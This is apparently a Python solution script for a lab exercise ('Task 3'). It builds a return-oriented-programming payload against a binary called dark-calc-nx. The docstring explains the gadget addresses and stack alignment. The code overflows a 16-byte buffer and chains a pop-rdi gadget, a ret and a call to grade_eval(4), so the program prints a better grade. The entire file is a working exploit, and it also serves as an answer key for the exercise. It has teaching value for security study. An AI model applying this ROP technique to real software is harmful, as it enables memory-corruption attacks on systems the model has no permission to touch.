#!/usr/bin/env python3
"""Task 3: build the payload for attack/dark-calc-nx (ROP).

dark-calc-nx is a non-PIE binary with NX enabled and ASLR active, so we
cannot execute shellcode on the stack and cannot hardcode stack
addresses. Instead we chain gadgets from the fixed .text segment (the
gadget range 0x4019d0-0x401ae3 is __libc_csu_init):

  0x401a33: 5f c3            pop %rdi; ret     (inside 41 5f = pop %r15)
  0x401a34: c3               ret               (stack-alignment padding)

ROP chain (written over the saved rbp / return address of input):
  [24 .. 31] 0x401a33  pop rdi; ret
  [32 .. 39] 4          argument for grade_eval
  [40 .. 47] 0x401a34  ret (aligns rsp for printf's SSE movaps)
  [48 .. 55] 0x401978  grade_eval(4) -> "Hope A will be your grade!"

Alignment: at input's return rsp = rbp+16 (rbp is 16-aligned). After
pop rdi and the padding ret, grade_eval is entered with rsp % 16 == 8,
so inside grade_eval the call to printf is correctly 16-byte aligned.
"""
import struct
import sys

POP_RDI_RET = 0x401A33
RET = 0x401A34
GRADE_EVAL = 0x401978

payload = (
    b"A" * 16                       # expression buffer
    + b"B" * 8                      # saved rbp (overwritten, unused)
    + struct.pack("<Q", POP_RDI_RET)
    + struct.pack("<Q", 4)
    + struct.pack("<Q", RET)
    + struct.pack("<Q", GRADE_EVAL)
    + b"\n"
)

sys.stdout.buffer.write(payload)
